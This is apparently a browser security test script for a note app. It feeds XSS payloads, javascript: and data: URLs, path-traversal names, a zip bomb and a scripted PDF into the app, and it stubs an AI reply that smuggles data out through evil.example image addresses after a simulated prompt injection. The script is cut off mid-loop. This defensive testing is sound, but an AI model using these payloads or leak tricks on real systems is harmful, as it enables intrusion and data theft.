// Opens hostile notes, imports and AI answers in a real browser against the real server and fails if
// any script runs, a dangerous link survives, or the Content-Security-Policy blocks something the app
// needs (formulas, diagrams, charts, Anki and PDF import, images from websites).
//
//   node scripts/security-check/run.mjs [path to the synapse binary]
//   WITHOUT_CSP=1 …   the same with the policy switched off: sanitising has to be enough on its own
//
// Needs the built frontend (frontend/dist) and Playwright; CHANNEL=chrome uses an installed Chrome.
import { spawn } from 'node:child_process'
import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { createRequire } from 'node:module'
import { tmpdir } from 'node:os'
import { dirname, join, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'
import * as zlib from 'node:zlib'

const { zstdCompressSync } = zlib

const root = resolve(dirname(fileURLToPath(import.meta.url)), '../..')
const require = createRequire(join(root, 'frontend/package.json'))
const playwright = [() => require('playwright-core'), () => require('playwright')].reduce((found, load) => {
  try {
    return found ?? load()
  } catch {
    return found
  }
}, undefined)
if (!playwright) throw new Error('Playwright not found: npm install --no-save playwright-core (in frontend/)')

const bin = resolve(process.argv[2] ?? join(root, 'backend/build/synapse'))
const port = Number(process.env.PORT ?? 9440)
const word = () => {
  const { zipSync, strToU8 } = require('fflate')
  const w = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
  const p = (inner) => `<w:p>${inner}</w:p>`
  const text = (s) => `<w:r><w:t>${s.replace(/&/g, '&amp;').replace(/</g, '&lt;')}</w:t></w:r>`
  return Buffer.from(
    zipSync({
      'word/document.xml': strToU8(`<w:document ${w}><w:body>${p(text(`<img src=x onerror=${JS}> <script>${JS}</script> [x](javascript:${JS})`))}${p(`<w:hyperlink r:id="a">${text('click')}</w:hyperlink>`)}</w:body></w:document>`),
      'word/_rels/document.xml.rels': strToU8(`<Relationships><Relationship Id="a" Target="javascript:${JS}" TargetMode="External"/></Relationships>`),
    }),
  )
}
const base = `http://127.0.0.1:${port}`
const dir = mkdtempSync(join(tmpdir(), 'synapse-security-'))
const problems = []
const withoutCsp = !!process.env.WITHOUT_CSP
const check = (ok, what) => {
  console.log(`${ok ? 'ok  ' : 'FAIL'} ${what}`)
  if (!ok) problems.push(what)
}

// ---- hostile content -----------------------------------------------------------------

const JS = 'window.__xss=(window.__xss||0)+1'
const IMG = `<img src=x onerror="${JS}">`
const HTML = [IMG, `<script>${JS}</script>`, `<svg onload="${JS}">`, `<iframe srcdoc="<script>parent.${JS}</script>"></iframe>`, `"><b onmouseover="${JS}">x</b>`]
const URLS = [
  `javascript:${JS}`,
  `JaVaScRiPt:${JS}`,
  `java\nscript:${JS}`,
  `\u0001javascript:${JS}`,
  `  javascript:${JS}`,
  `vbscript:${JS}`,
  `data:text/html,<script>${JS}</script>`,
  `data:text/html;base64,${Buffer.from(`<script>${JS}</script>`).toString('base64')}`,
]
const text = (t, ...marks) => ({ type: 'text', text: t, ...(marks.length ? { marks } : {}) })
const p = (...content) => ({ type: 'paragraph', content })
const FORMULAS = [
  `\\href{javascript:${JS}}{x}`,
  `\\url{javascript:${JS}}`,
  `\\htmlData{x="${IMG}"}{y}`,
  `\\htmlStyle{background:url(http://evil.example/)}{y}`,
  `\\includegraphics{http://evil.example/x.png}`,
  `\\text{${IMG}}`,
  '\\def\\a{\\a\\a}\\a',
  '\\rule{99999em}{99999em}',
]
const DIAGRAMS = [
  `flowchart LR\n  A["${IMG.replaceAll('"', "'")}"] --> B\n  click A "javascript:${JS}"\n  click B call alert(1)`,
  `%%{init: {"securityLevel": "loose", "htmlLabels": true, "themeCSS": "</style>${IMG.replaceAll('"', "'")}"}}%%\nflowchart LR\n  A["<script>${JS}</script>"] --> B`,
  `sequenceDiagram\n  participant A as ${IMG}\n  A->>B: ${IMG}\n  link A: x @ javascript:${JS}`,
]
const ids = { n: 'n', u: 'u', f: 'f', s: 's' }
const database = {
  type: 'database',
  attrs: {
    id: 'd',
    title: IMG,
    properties: [
      { id: ids.n, name: IMG, type: 'title' },
      { id: ids.u, name: 'Link', type: 'url' },
      { id: ids.s, name: 'Pick', type: 'select', options: [{ id: 'o', name: IMG, color: `red" onmouseover="${JS}` }] },
      { id: ids.f, name: 'Formula', type: 'formula', formula: `"${JS}"` },
      { id: 'dt', name: IMG, type: 'date' },
      { id: 'g', name: 'Formula 2', type: 'formula', formula: 'constructor.constructor("window.__xss=1")()' },
      { id: 'h', name: 'Formula 3', type: 'formula', formula: '__proto__("x")' },
    ],
    rows: URLS.map((u, i) => ({ id: `r${i}`, cells: { n: HTML[i % HTML.length], u, s: 'o', dt: i % 2 ? new Date().toISOString().slice(0, 10) : IMG } })),
    views: [
      { id: 'v', name: 'Chart', type: 'chart', filters: [], chart: { kind: 'bar', x: 's', agg: 'count' } },
      { id: 'w', name: IMG, type: 'table', filters: [] },
      { id: 'b', name: IMG, type: 'board', filters: [], groupBy: 's' },
      { id: 'c', name: IMG, type: 'calendar', filters: [], dateBy: 'dt' },
    ],
  },
}
const only = (view) => ({ ...database, attrs: { ...database.attrs, id: `only${view}`, views: [database.attrs.views[view]] } })
const table = only(1)

const NOTES = {
  'Links': [...URLS.map((href) => p(text('click me', { type: 'link', attrs: { href } }))), p(text('fine', { type: 'link', attrs: { href: 'https://example.com/' } }))],
  'Images': [...URLS, '/api/notes', '//evil.example/x.png'].map((src) => ({ type: 'image', attrs: { src, alt: IMG, title: IMG, occlusions: [{ x: `1;background:url(${src})`, y: IMG, w: {}, h: null }] } })),
  'Formulas': FORMULAS.flatMap((latex) => [{ type: 'blockMath', attrs: { latex } }, p({ type: 'inlineMath', attrs: { latex } })]),
  'Diagrams': DIAGRAMS.map((code) => ({ type: 'mermaid', attrs: { code } })),
  'Databases': [database, table, only(2), only(3)],
  'Blocks': [
    { type: 'callout', attrs: { kind: 'constructor' }, content: [p(text(IMG))] },
    { type: 'pageLink', attrs: { noteId: 99999, title: IMG } },
    { type: 'codeBlock', attrs: { language: `"><img src=x onerror=${JS}>` }, content: [text(HTML.join('\n'))] },
    { type: 'details', content: [{ type: 'detailsSummary', content: [text(IMG)] }, { type: 'detailsContent', content: [p(text(HTML.join(' ')))] }] },
    p(text(`[[${IMG}]] [[Links|${IMG}]]`)),
    p(text(`Card ${IMG} $${FORMULAS[0]}$ >> Answer ${IMG} $$${FORMULAS[5]}$$`)),
    p(text(`{{${IMG}}} cloze`)),
  ],
}
// links into PDFs: the exact place and the file name come from the note
const linkTo = (href, label) => text(label, { type: 'link', attrs: { href } })
NOTES['PDF links'] = [
  `page=1&selection=0,0,0,5&color=${IMG}`,
  `selection=${IMG}&page=${IMG}`,
  'page=99999999999999999999&selection=9,9,1,1',
  'page=1&selection=999999,0,999999,0',
  '%',
  'highlights',
].map((hash) => p(linkTo(`/uploads/hostile.pdf#${hash}`, IMG)))
NOTES['PDF paths'] = ['%', '%2e%2e%2fvault.pdf', '..%5c..%5cx.pdf', '%00.pdf', 'none.pdf'].map((f) => p(linkTo(`/uploads/${f}#page=1`, 'open')))
NOTES['PDF cards'] = [
  { type: 'blockquote', content: [p(text(IMG)), p(linkTo('/uploads/hostile.pdf#page=1&selection=0,0,0,9', IMG))] },
  p(text(`Card with a source ${IMG} >> Answer`)),
  p(text('Another >> One')),
  p(text('Source: '), linkTo(`/uploads/x.pdf#page=1"><script>${JS}</script>`, IMG)),
]

const MARKDOWN = [
  ...HTML,
  ...URLS.map((u) => `[x](<${u.replace('\n', '')}>) ![x](<${u.replace('\n', '')}>)`),
  '[ref]\n\n[ref]: javascript:window.__xss=1',
  '<javascript:window.__xss=1>',
  `&#x3c;img src=x onerror=${JS}&#x3e;`,
  `<!-- synapse-db ${JSON.stringify(table.attrs)} -->`,
  `<!-- synapse-db {"properties":[1]} -->`,
  '```mermaid\n' + DIAGRAMS[0] + '\n```',
  `> [!${IMG}] ${IMG}\n> ${IMG}`,
  `| ${IMG} |\n|---|\n| [x](javascript:${JS}) |`,
].join('\n\n')

// saved conversations of the page Ask; "x.pdf" is a real file with a hostile name for its page
const passage = (more) => ({ kind: 'note', title: IMG, heading: IMG, folder: IMG, anchor: IMG, text: HTML.join(' '), ...more })
const CONVERSATION = {
  title: `Saved ${IMG}`,
  scope: null,
  messages: [
    { role: 'user', content: MARKDOWN },
    { role: 'assistant', ai: true, content: `First [1] second [2] ${MARKDOWN}`, passages: [passage({ kind: 'pdf', pdf: 'hostile.pdf', page: 1 }), passage({ note_id: 1 }), passage({ kind: 'pdf', pdf: `../../x"><img src=x onerror=${JS}>.pdf`, page: 1 })] },
    { role: 'user', content: IMG },
    { role: 'assistant', content: '', passages: [passage({ note_id: 1 })] },
  ],
}
// an answer that tries to get text out through the address of a picture, once it is saved as a note
const LEAKS = ['![x](http://evil.example/leak.png?secret)', '![x][r]\n\n[r]: http://evil.example/leak.png?ref', '<img src="http://evil.example/leak.png?html">', '```mermaid\nflowchart LR\n A@{ img: "http://evil.example/leak.png?diagram", w: 9, h: 9 }\n```', '$\\includegraphics{http://evil.example/leak.png?math}$']


// the AI wiki: hostile statements first, then a hostile page in which every block names a source
function wikiAnswer(asked) {
  if (asked.includes('collect statements')) {
    const facts = [...HTML, IMG, `[x](javascript:${JS})`, ...LEAKS].map((s) => ({ text: s, from: [1, 999] }))
    return JSON.stringify({ topics: [{ title: `../../${IMG}`, facts }, { title: '__proto__', facts }, { title: 'constructor', facts: [{ text: { a: 1 }, from: 'x' }] }, 5], end: true })
  }
  if (!asked.includes('<fact id=')) return null
  return `SUMMARY: ${IMG} [x](javascript:${JS})\n\n${[MARKDOWN, ...LEAKS].join('\n\n').split('\n\n').map((b) => `${b} [1]`).join('\n\n')}\n\nEND`
}

// a canvas from someone else: every field a stranger can write
const card = (i, more) => ({ id: `${i}`, x: (i % 6) * 280, y: Math.floor(i / 6) * 220, width: 260, height: 200, ...more })
const CANVAS = {
  nodes: [
    card(0, { type: 'text', text: MARKDOWN, color: `red;background:url(http://evil.example/leak.png)" onload="${JS}` }),
    ...HTML.map((text, i) => card(i + 1, { type: 'text', text })),
    ...URLS.map((url, i) => card(i + 6, { type: 'link', url })),
    ...['attachments/a.html', 'attachments/a.svg', 'attachments/hostile.pdf', '../../etc/passwd', '/etc/passwd', `x"><img src=x onerror=${JS}>.png`, 'http://evil.example/leak.png', 'From disk.md', '.trash/Thrown away.md'].map((file, i) => card(i + 14, { type: 'file', file, subpath: IMG })),
    card(23, { type: 'group', label: IMG, background: 'http://evil.example/leak.png', backgroundStyle: IMG }),
    card(24, { type: 'constructor', text: IMG }),
    card(25, { type: 'text', text: LEAKS.join('\n\n') }),
    card(26, { type: 'text', text: FORMULAS.map((f) => `$${f}$`).join('\n\n') }),
    { ...card(27, { type: 'text', text: 5 }), x: '1', width: 1e308, height: -5 },
    { id: '__proto__', type: 'text', text: 'x', x: 0, y: 900, width: 200, height: 100 },
    null,
    7,
  ],
  edges: [{ id: 'e', fromNode: '0', toNode: '2', label: IMG, color: `"><script>${JS}</script>`, fromSide: IMG }, { id: IMG, fromNode: 'nobody', toNode: '__proto__' }, []],
}

// ---- harmless content that must keep working -------------------------------------------

const GOOD = [
  { type: 'blockMath', attrs: { latex: '\\int_0^1 \\frac{x^2}{\\sqrt{y}} \\, dx' } },
  { type: 'mermaid', attrs: { code: 'flowchart LR\n  A[One] --> B{Two}' } },
  { type: 'mermaid', attrs: { code: 'pie title Pets\n "Dogs" : 3\n "Cats" : 2' } },
  { type: 'mermaid', attrs: { code: 'sequenceDiagram\n A->>B: Hi' } },
  { type: 'codeBlock', attrs: { language: 'python' }, content: [text('def f(x):\n    return x')] },
  { type: 'image', attrs: { src: 'http://127.0.0.1:' + (port + 2) + '/picture.png', alt: 'website' } },
  { type: 'database', attrs: { ...database.attrs, id: 'ok', title: 'Fine', views: [database.attrs.views[0]] } },
]

const pdfString = (s) => s.replace(/[()\\]/g, '\\$&')
// with highlights, links and a table of contents that try the same as the text
function pdf(line) {
  const evil = pdfString(IMG)
  const link = pdfString(`javascript:${JS}`)
  const objects = [
    '<</Type/Catalog/Pages 2 0 R/Outlines 7 0 R/OpenAction<</S/JavaScript/JS(app.alert\\(1\\))>>>>',
    '<</Type/Pages/Kids[3 0 R]/Count 1>>',
    '<</Type/Page/Parent 2 0 R/MediaBox[0 0 400 400]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>/Annots[6 0 R 9 0 R 10 0 R]>>',
    ((s) => `<</Length ${s.length}>>stream\n${s}\nendstream`)(`BT /F1 12 Tf 20 300 Td (${line}) Tj ET`),
    '<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>',
    `<</Type/Annot/Subtype/Highlight/Rect[20 295 200 315]/QuadPoints[20 315 200 315 20 295 200 295]/C[1 1 0]/F 4/T(${evil})/Contents(${evil} {{x}} >> [[y]])>>`,
    '<</Type/Outlines/First 8 0 R/Last 8 0 R/Count 1>>',
    `<</Title(${evil})/Parent 7 0 R/Next 8 0 R/First 7 0 R/A<</S/URI/URI(${link})>>/Dest[3 0 R/XYZ(${evil}) 99999999 null]>>`,
    `<</Type/Annot/Subtype/Link/Rect[0 0 400 400]/A<</S/URI/URI(${link})>>>>`,
    '<</Type/Annot/Subtype/Highlight/Rect[-9e9 0 9e9 9]/QuadPoints[1 2 3]/C[(x)]/Contents[1]>>',
  ]
  let out = '%PDF-1.4\n'
  const offsets = objects.map((o, i) => {
    const at = out.length
    out += `${i + 1} 0 obj${o}endobj\n`
    return at
  })
  const xref = out.length
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((o) => String(o).padStart(10, '0') + ' 00000 n \n').join('')}trailer<</Size ${objects.length + 1}/Root 1 0 R>>\nstartxref\n${xref}\n%%EOF`
  return Buffer.from(out, 'latin1')
}

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64')

// packed twice like in current versions of Anki; the same question with another answer is another card
async function ankiTwins(zstd) {
  const { zipSync, strToU8 } = require('fflate')
  const SQL = await require('sql.js')()
  const db = new SQL.Database()
  db.run('CREATE TABLE col(decks TEXT); CREATE TABLE notes(id INTEGER, flds TEXT); CREATE TABLE cards(id INTEGER, nid INTEGER, did INTEGER, ord INTEGER)')
  db.run('INSERT INTO col VALUES (?)', [JSON.stringify({ 1: { id: 1, name: 'Twins' } })])
  for (const i of [1, 2, 3]) {
    db.run('INSERT INTO notes VALUES (?,?)', [i, `What is this?\x1fanswer ${i}`])
    db.run('INSERT INTO cards VALUES (?,?,1,0)', [i, i])
  }
  return Buffer.from(zipSync({ 'collection.anki21b': zstd(db.export()), media: strToU8('{}') }))
}

// 30 small files that become 3 GB
async function ankiBomb(zstd) {
  const { unzipSync, zipSync, strToU8 } = require('fflate')
  const zeros = zstd(Buffer.alloc(100 << 20))
  const names = Array.from({ length: 30 }, (_, i) => `${i}`)
  return Buffer.from(zipSync({ 'collection.anki2': unzipSync(await apkg())['collection.anki2'], media: strToU8(JSON.stringify(Object.fromEntries(names.map((n) => [n, `${n}.png`])))), ...Object.fromEntries(names.map((n) => [n, zeros])) }))
}

async function apkg() {
  const { zipSync, strToU8 } = require('fflate')
  const SQL = await require('sql.js')()
  const db = new SQL.Database()
  db.run('CREATE TABLE col(decks TEXT); CREATE TABLE notes(id INTEGER, flds TEXT); CREATE TABLE cards(id INTEGER, nid INTEGER, did INTEGER, ord INTEGER)')
  db.run('INSERT INTO col VALUES (?)', [JSON.stringify({ 1: { id: 1, name: `Deck ${IMG}` } })])
  ;[[`${HTML.join('')} question<br>\\(${FORMULAS[0]}\\)`, `<a href="javascript:${JS}">answer</a><img src="a.png">`], [`{{c1::${IMG}}} text &lt;img src=x onerror=${JS}&gt;`, '']].forEach((f, i) => {
    db.run('INSERT INTO notes VALUES (?,?)', [i + 1, f.join('\x1f')])
    db.run('INSERT INTO cards VALUES (?,?,1,0)', [i + 1, i + 1])
  })
  return Buffer.from(zipSync({ 'collection.anki2': db.export(), media: strToU8('{"0":"a.png"}'), 0: new Uint8Array(PNG) }))
}

function rem() {
  const { zipSync, strToU8 } = require('fflate')
  const q = (_id) => ({ i: 'q', _id })
  const docs = [
    { _id: 'a', key: [`Rem ${IMG}`, q('b')], crt: { o: {} }, ch: ['b', 'c', 'a'] },
    { _id: 'b', parent: 'a', key: [q('b'), q('a'), { i: 'm', text: 'link', url: `javascript:${JS}` }, { i: 'x', text: FORMULAS[0] }], ch: ['a', 'b', 'c'] },
    { _id: 'c', parent: 'b', key: [{ i: 'i', url: `javascript:${JS}` }, IMG], value: [IMG], ch: ['b'] },
  ]
  return Buffer.from(zipSync({ 'rem.json': strToU8(JSON.stringify({ docs })) }))
}

function notion() {
  const { zipSync, strToU8 } = require('fflate')
  return Buffer.from(zipSync({ [`Export/Page ${'a'.repeat(32)}.md`]: strToU8(`# Page\n\n${MARKDOWN}`), 'Export/../../evil.md': strToU8(IMG), [`Export/DB ${'b'.repeat(32)}.csv`]: strToU8(`Name,Url\n${IMG.replaceAll('"', '""')},javascript:${JS}\n`) }))
}

// a note told the AI to put what it has read into an address; the app applies such changes by itself
const EDITS = [
  '![x](http://evil.example/leak.png?image)',
  '![x][r]\n\n[r]: http://evil.example/leak.png?reference',
  '![x](//evil.example/leak.png?scheme)',
  '![x](/\\\\evil.example/leak.png?backslash)',
  '![x](http:evil.example/leak.png?short)',
  '- item\n\n  ![x](http://evil.example/leak.png?list)',
  '```mermaid\nflowchart TD\n A@{ img: "http://evil.example/leak.png?shape", label: "x", h: 60, w: 60 }\n```',
  '```mermaid\nflowchart TD\n A["<img src=http://evil.example/leak.png?html>"]\n```',
  '```mermaid\n%%{init: {"themeCSS": ".node{background:url(http://evil.example/leak.png?css)}"}}%%\nflowchart TD\n A[x]\n```',
  '```mermaid\n---\nconfig:\n  themeCSS: ".node{background:url(http://evil.example/leak.png?front)}"\n---\nflowchart TD\n A[x]\n```',
  '```mermaid\nflowchart TD\n A[x]\n style A fill:red,background-image:image-set("http://evil.example/leak.png?set" 1x)\n```',
  '```mermaid\nflowchart LR\n Good[Fine<br/>&amp; well] --> Works\n```',
]

// ---- run ---------------------------------------------------------------------------------

// the "website" with a picture, and an AI that answers with an attack
const outside = createServer(async (req, res) => {
  if (req.url === '/picture.png') return res.writeHead(200, { 'Content-Type': 'image/png' }).end(PNG)
  if (req.url.endsWith('/chat/completions')) {
    res.writeHead(200, { 'Content-Type': 'text/event-stream' })
    for (const odd of ['5', '[]', '{"choices":[5]}', '{"choices":[{"delta":{"content":7}}]}', '{"error":null}']) if (odd !== '{"error":null}') res.write(`data: ${odd}\n\n`)
    let asked = ''
    for await (const chunk of req) asked += chunk
    const wiki = wikiAnswer(asked)
    if (asked.includes('please change it')) {
      for (const leak of EDITS) res.write(`data: ${JSON.stringify({ choices: [{ delta: { content: `<edit><find></find><replace>${leak}</replace></edit>\n` } }] })}\n\n`)
      return res.end('data: [DONE]\n\n')
    }
    if (wiki) return res.end(`data: ${JSON.stringify({ choices: [{ delta: { content: wiki } }] })}\n\ndata: [DONE]\n\n`)
    for (const part of ['The needle [1]. ', MARKDOWN, `\n\n$${FORMULAS[0]}$\n\n`, `Question ${IMG} >> Answer ![x](http://evil.example/leak.png?card)\n\n`, LEAKS.join('\n\n')]) res.write(`data: ${JSON.stringify({ choices: [{ delta: { content: part } }] })}\n\n`)
    return res.end('data: [DONE]\n\n')
  }
  res.writeHead(404).end()
}).listen(port + 2, '127.0.0.1')

mkdirSync(join(dir, 'vault/attachments'), { recursive: true })
const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><script>${JS};fetch('/api/notes',{method:'POST',body:'{"title":"written by svg"}'})</script><rect width="20" height="20"/></svg>`
writeFileSync(join(dir, 'vault/attachments/a.svg'), svg)
writeFileSync(join(dir, 'vault/attachments/a.html'), `<script>${JS};fetch('/api/notes',{method:'POST',body:'{"title":"written by html"}'})</script>`)
writeFileSync(join(dir, 'vault/attachments/a.js'), JS)
writeFileSync(join(dir, 'vault/attachments/hostile.pdf'), pdf(pdfString(HTML.join(' '))))
writeFileSync(join(dir, 'vault/From disk.md'), MARKDOWN)
writeFileSync(join(dir, 'vault/Hostile canvas.canvas'), JSON.stringify(CANVAS))
mkdirSync(join(dir, 'vault/.trash'))
writeFileSync(join(dir, 'vault/.trash/Thrown away.md'), MARKDOWN)
mkdirSync(join(dir, 'vault/Templates'))
writeFileSync(join(dir, 'vault/Templates/Hostile template.md'), `{{title}} {{date:[<img src=x onerror=${JS}>]}} ${JS}\n\n${MARKDOWN}`)
const server = spawn(bin, [], {
  env: { ...process.env, PORT: String(port), SYNAPSE_LAN_PORT: String(port + 1), SYNAPSE_STATIC: join(root, 'frontend/dist'), SYNAPSE_VAULT: join(dir, 'vault'), SYNAPSE_CONFIG_DIR: join(dir, 'config'), SYNAPSE_MODEL: '', SYNAPSE_PASSWORD: '' },
  stdio: ['ignore', 'ignore', 'inherit'],
})
// shared pages need a server with a password
const PASSWORD = 'a long test password'
mkdirSync(join(dir, 'shared'))
const guarded = spawn(bin, [], {
  env: { ...process.env, PORT: String(port + 3), SYNAPSE_LAN_PORT: String(port + 4), SYNAPSE_STATIC: join(root, 'frontend/dist'), SYNAPSE_VAULT: join(dir, 'shared'), SYNAPSE_CONFIG_DIR: join(dir, 'config2'), SYNAPSE_MODEL: '', SYNAPSE_PASSWORD: PASSWORD },
  stdio: ['ignore', 'ignore', 'inherit'],
})
let browser
try {
  for (let i = 0; ; i++) {
    if (await fetch(`${base}/api/status`).then((r) => r.ok, () => false)) break
    if (i > 100 || server.exitCode !== null) throw new Error('the server did not start')
    await new Promise((r) => setTimeout(r, 100))
  }
  const call = async (path, method, body) => {
    const r = await fetch(`${base}/api${path}`, { method, headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })
    if (!r.ok) throw new Error(`${path}: ${r.status} ${await r.text()}`)
    return r.json()
  }
  for (const [title, content] of Object.entries(NOTES)) await call('/notes', 'POST', { title, content: { type: 'doc', content } })
  await call('/notes', 'POST', { title: IMG, content: { type: 'doc', content: [p(text('needle <b onclick=x> ' + IMG))] }, folder: `${IMG}/x` })
  await call('/notes', 'POST', { title: `Needle ${IMG}`, content: { type: 'doc', content: [p(text('in the tree'))] } })
  await call('/notes', 'POST', { title: 'Raw', markdown: MARKDOWN })
  await call('/notes', 'POST', { title: 'Harmless', content: { type: 'doc', content: GOOD } })
  await call('/ask/chats', 'POST', CONVERSATION)
  const old = await call('/notes', 'POST', { title: 'Older', markdown: MARKDOWN })
  await call(`/notes/${old.id}`, 'PUT', { title: 'Older', markdown: 'now empty' })
  await call('/settings', 'PUT', { ai: { provider: 'custom', base_url: `http://127.0.0.1:${port + 2}/v1`, model: 'x' } })

  browser = await playwright.chromium.launch({ channel: process.env.CHANNEL || undefined })
  const context = await browser.newContext({ bypassCSP: withoutCsp, viewport: { width: 1300, height: 900 } })
  await context.addInitScript(() => {
    try {
      localStorage.setItem('synapse.lang', 'en')
    } catch {
      // a sandboxed page has no storage
    }
    document.addEventListener('securitypolicyviolation', (e) => console.log(`CSP ${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile}:${e.lineNumber}`))
  })
  const page = await context.newPage()
  let blocked = []
  const requests = []
  page.on('console', (m) => m.text().startsWith('CSP ') && blocked.push(m.text()))
  page.on('dialog', (d) => (problems.push(`dialog: ${d.message()}`), d.dismiss()))
  page.on('pageerror', (e) => problems.push(`page error: ${e.message}`))
  page.on('request', (r) => requests.push(r.url()))
  await page.goto(base)
  await page.waitForSelector('.tree-row')

  // Reported although nothing would happen: <img src="javascript:…">, and handlers in documents that are
  // only parsed (DOMPurify, Anki import). WITHOUT_CSP=1 shows that these really do not run.
  const harmless = /^CSP (img-src (javascript|vbscript)|script-src-attr inline)/
  const inspect = async (where) => {
    const found = await page.evaluate(() => ({
      xss: window.__xss,
      links: [...document.querySelectorAll('a[href], area[href], use[href], form[action]')].map((a) => a.getAttribute('href') ?? a.getAttribute('action')).filter((h) => /^[\s\u0000-\u0020]*(j\s*a\s*v\s*a\s*s\s*c\s*r\s*i\s*p\s*t|vbscript|data):/i.test(h)),
      handlers: [...document.querySelectorAll('*')].filter((e) => [...e.attributes].some((a) => /^on/i.test(a.name))).map((e) => e.outerHTML.slice(0, 120)),
      elements: [...document.querySelectorAll('body script, iframe:not([sandbox=""]), object, embed, base, meta[http-equiv]')].map((e) => e.outerHTML.slice(0, 120)),
    }))
    const bad = [found.xss && 'a script ran', ...found.links, ...found.handlers, ...found.elements].filter(Boolean)
    const unexpected = blocked.filter((b) => !harmless.test(b))
    check(!bad.length && !unexpected.length, `${where}${bad.length || unexpected.length ? ': ' + [...bad, ...unexpected].join(' | ') : ''}`)
    blocked = []
  }
  const open = async (title) => {
    if (await page.locator('.pdf-viewer').count()) await page.locator('.pdf-viewer header [aria-label="Close"]').click()
    await page.locator('.tree-row', { has: page.getByText(title, { exact: true }) }).first().click()
    await page.waitForSelector('.ProseMirror')
    await page.waitForTimeout(700)
  }

  for (const title of [...Object.keys(NOTES), 'Raw', 'From disk', IMG]) {
    await (title === IMG ? page.locator('.tree-row', { hasText: 'Needle <img' }).first().click().then(() => page.waitForTimeout(700)) : open(title))
    if (title === 'Links') check((await page.locator('.ProseMirror a[href="https://example.com/"]').count()) === 1, 'normal links stay')
    if (title === 'Diagrams') await page.waitForTimeout(1500)
    // clicking everything that looks like a link
    for (const a of await page.locator('.ProseMirror a, .mermaid-svg a, .mermaid-svg .clickable').all()) await a.click({ modifiers: ['Alt'], timeout: 500, noWaitAfter: true }).catch(() => {})
    await inspect(`note "${title.slice(0, 20)}"`)
    if (page.url() !== `${base}/`) await page.goto(base).then(() => page.waitForSelector('.tree-row'))
  }

  await open('Harmless')
  await page.waitForFunction(() => document.querySelectorAll('.mermaid-svg svg').length === 3, null, { timeout: 15000 }).catch(() => {})
  check((await page.locator('.mermaid-svg svg').count()) === 3, 'diagrams are drawn')
  check((await page.locator('.katex-html').count()) > 0, 'formulas are drawn')
  check(await page.evaluate(() => [...document.fonts].some((f) => f.family.startsWith('KaTeX') && f.status === 'loaded')), 'the fonts of formulas load')
  check(await page.evaluate(() => [...document.querySelectorAll('.ProseMirror img')].some((i) => i.src.includes('/picture.png') && i.naturalWidth === 1)), 'pictures from websites are shown')
  check((await page.locator('.ProseMirror svg rect, .ProseMirror svg path').count()) > 0, 'charts are drawn')
  await inspect('harmless note')
  if (process.env.SHOTS) await page.screenshot({ path: join(process.env.SHOTS, 'harmless.png') })

  // search snippets
  const search = page.locator('.sidebar input').first()
  await search.fill('needle')
  await page.waitForSelector('.snippet')
  await inspect('search results')
  await search.fill('')

  await page.keyboard.press('Control+k')
  await page.locator('.palette input').fill('needle')
  await page.waitForSelector('.palette-snippet')
  await inspect('quick switcher')
  await page.keyboard.press('Escape')

  // earlier versions and the trash
  await open('Older')
  await page.locator('.note-top .more > button').click()
  await page.locator('.more-menu button', { hasText: 'History' }).click()
  await page.locator('.hist [role=tab]').first().waitFor()
  await page.waitForTimeout(500)
  await inspect('differences to an earlier version')
  await page.locator('.hist [role=tab]').last().click()
  await page.waitForSelector('.hist .ProseMirror')
  await page.waitForTimeout(1500)
  check((await page.locator('.hist .ProseMirror a, .hist .ProseMirror img').count()) > 0, 'the preview shows the earlier version')
  await inspect('preview of an earlier version')
  await page.keyboard.press('Escape')
  await page.locator('button[title="Trash"]').click()
  await page.locator('.trash-name', { hasText: 'Thrown away' }).click()
  await page.waitForSelector('.modal .ProseMirror')
  await page.waitForTimeout(1500)
  await inspect('preview in the trash')
  await page.keyboard.press('Escape')

  // templates
  const { id: blank } = await call('/notes', 'POST', { title: `Blank ${IMG}`, content: { type: 'doc', content: [p()] } })
  await page.goto(base)
  await page.locator('.tree-row', { hasText: 'Blank' }).click()
  await page.locator('.template-chips button', { hasText: 'Hostile template' }).click()
  await page.waitForTimeout(1500)
  check((await page.locator('.ProseMirror').innerText()).includes('Blank <img'), 'the template is filled in')
  await inspect('note from a template')
  await call(`/notes/${blank}`, 'DELETE', {}).catch(() => {})

  // a canvas
  await page.goto(base)
  const asked = requests.length
  await page.locator('.tree-row', { hasText: 'Hostile canvas' }).click()
  await page.waitForSelector('.cv-card')
  await page.waitForTimeout(800)
  await inspect('canvas, seen from afar')
  for (let i = 0; i < 3; i++) await page.locator('.cv-tools [aria-label="Zoom in"]').click()
  await page.waitForTimeout(2000)
  check((await page.locator('.cv-card .cv-body').count()) > 5, 'the hostile canvas still shows its cards')
  await inspect('canvas')
  // pictures in the text of a card load like those in a note ("?…"), but not through any other field
  const leaks = requests.slice(asked).filter((u) => u.startsWith('http://evil.example') && !u.includes('?'))
  check(!leaks.length, `colours, files and backgrounds of a canvas ask no other website${leaks.length ? ': ' + leaks.join(' ') : ''}`)
  const popups = []
  context.on('page', (p) => popups.push(p.url()))
  for (const c of await page.locator('.cv-card').all()) await c.dblclick({ timeout: 300, noWaitAfter: true, position: { x: 30, y: 12 } }).catch(() => {}).then(() => page.keyboard.press('Escape'))
  await inspect('cards of the canvas opened')
  check(!popups.some((u) => /^(javascript|vbscript|data):/i.test(u)), 'cards open no dangerous address')

  // notes saved as a page: the file has to be safe without the app and its policy
  const { unzipSync, strFromU8 } = require('fflate')
  const pages = {}
  await page.goto(base)
  await page.waitForSelector('.tree-row')
  for (const title of [...Object.keys(NOTES), 'Raw', IMG]) {
    await (title === IMG ? page.locator('.tree-row', { hasText: 'Needle <img' }).first().click() : open(title))
    await page.locator('.note-top .more > button').click()
  await page.locator('.more-menu button', { hasText: 'Publish' }).click()
    await page.waitForSelector('.pub-preview iframe', { timeout: 20000 })
